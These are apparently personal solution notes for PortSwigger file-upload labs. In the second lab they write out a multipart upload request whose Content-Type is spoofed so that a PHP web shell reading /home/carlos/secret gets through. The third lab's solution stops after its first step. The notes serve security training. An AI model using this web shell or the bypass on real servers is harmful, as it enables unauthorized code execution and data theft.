<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload):<br>Remote code execution via web shell upload

</summary>

***This lab contains a vulnerable image upload function. It doesn't perform any validation on the files users upload before storing them on the server's filesystem.<br>To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution

    1. Log in as `wiener:peter`.
    2. Upload a sample image. (1px ideally).
    3. Locate the file that has been uploaded. (i.e. files/avatars/image.png)
    4. Analyse the POST request made and the GET request of the image.
    5. [Change](https://portswigger.net/web-security/file-upload#exploiting-unrestricted-file-uploads-to-deploy-a-web-shell) the POST request and see it reflect to the GET request.
    6. Read secret and submit.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass):<br>Web shell upload via Content-Type restriction bypass

</summary>

***This lab contains a vulnerable image upload function. It attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this.<br>To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner.<br>You can log in to your own account using the following credentials: `wiener:peter`<br>***

- Solution

    1. Log in as `wiener:peter`.
    2. Upload a sample image. (1px ideally).
    3. Locate the file that has been uploaded. (i.e. files/avatars/image.png)
    4. Analyse the POST request made and the GET request of the image.
    5. `D`uplicate the `POST /my-account/avatar` request.
    6. On a duplicated POST request press `ea` to open and edit the request body.
    7. Edit the binary file
        ```diff
            -----------------------------110021003736074269862781810296
            Content-Disposition: form-data; name="avatar"; filename="exploit.php"
          - Content-Type: text/plain
          + Content-Type: image/png

            <?php echo file_get_contents('/home/carlos/secret'); ?>
            -----------------------------110021003736074269862781810296
            Content-Disposition: form-data; name="user"

            wiener
            -----------------------------110021003736074269862781810296
            Content-Disposition: form-data; name="csrf"

            XdvzQpIziILt34TaP4GY1nLyFeFXhMhR
            -----------------------------110021003736074269862781810296--
        ```
    8. Visit `/files/avatars/exploit.php`.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal):<br>Web shell upload via path traversal

</summary>

***This lab contains a vulnerable image upload function. The server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a [secondary vulnerability](https://portswigger.net/web-security/file-path-traversal).<br>To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution

    1. Log in as `wiener:peter`.

</details>
